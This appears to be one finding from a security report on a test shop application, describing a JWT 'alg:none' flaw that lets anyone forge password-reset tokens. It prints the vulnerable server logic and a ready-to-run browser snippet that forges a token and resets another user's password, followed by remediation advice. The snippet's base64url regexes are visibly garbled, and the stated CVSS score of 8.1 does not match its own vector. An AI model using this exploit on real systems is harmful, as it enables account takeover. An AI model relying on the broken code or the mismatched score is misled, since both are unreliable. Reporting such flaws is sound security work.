# 5. JWT "alg:none" — Password Reset Takeover ("Unsigned Reset")

### Vulnerability Title

Authentication bypass via JWT alg:none, allowing password reset /
account takeover of any user.

### Description

Password resets use a JWT that carries the target user_id. The reset
endpoint inspects the token header and, if the algorithm is none,
accepts the token *without verifying any signature* and trusts the
embedded claims:

> if alg.lower() == "none":\
> payload = json.loads(base64decode(token.split('.')\[1\])) \# no
> signature check\
> ...\
> UPDATE users SET password_hash = ? WHERE id = payload\['user_id'\]

Because an unsigned token is accepted, an attacker can forge a token for
*any* user_id with purpose:"reset" and reset that user's password
without knowing the server's secret key or the user's credentials. The
root cause is honouring the attacker-controlled alg field and accepting
none.

### Steps to Reproduce

1\. (Optional) Visit /account/forgot-password, enter
customer2@scalerkart.test to see the normal signed reset link.

2\. Open DevTools **Console** and forge an *unsigned* token, then submit
it to the reset endpoint:

> const
> b64=o=\>btoa(JSON.stringify(o)).replace(/=+\$/,'').replace(/\\/g,'-').replace(/\\/g,'\_');\
> const
> token=b64({alg:"none",typ:"JWT"})+"."+b64({user_id:3,purpose:"reset"})+".";\
> fetch('/account/reset-password',{method:'POST',headers:{'Content-Type':'application/json'},\
> body:JSON.stringify({token,new_password:"Hacked123!"})}).then(r=\>r.json()).then(console.log);

3\. The server responds {status: "password reset"} — the password of
user_id 3 (customer2) was changed using a forged, unsigned token, with
no authentication.

> <img src="assets/05-jwt-alg-none-unsigned-reset/media/image1.png"
> style="width:6.5in;height:3.94444in" /><img src="assets/05-jwt-alg-none-unsigned-reset/media/image2.png"
> style="width:6.5in;height:3.93056in" />

### Impact

• Complete account takeover of any user — customers, sellers, or
administrators — without credentials.

• Full authentication bypass; an attacker can lock legitimate users out
by changing their passwords.

• Theft of all data and actions available to the compromised accounts.

### Remediation

1\. Never accept the none algorithm. Explicitly specify the allowed
algorithm(s) server-side and verify the signature, e.g.
jwt.decode(token, KEY, algorithms=\["HS256"\]) — never derive the
algorithm from the token header.

2\. Use a well-maintained JWT library with secure defaults; reject
tokens that fail verification.

3\. Treat all token claims as untrusted until the signature is
validated; bind the reset token to a single user and a short expiry, and
invalidate it after use.

### CVSS Score

**CVSS v3.1: 8.1 (High)**

Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N

AV:N · AC:L · PR:N (no authentication required — reset endpoints are
public) · UI:N · S:U · C:H / I:H (takeover of any account) · A:N.
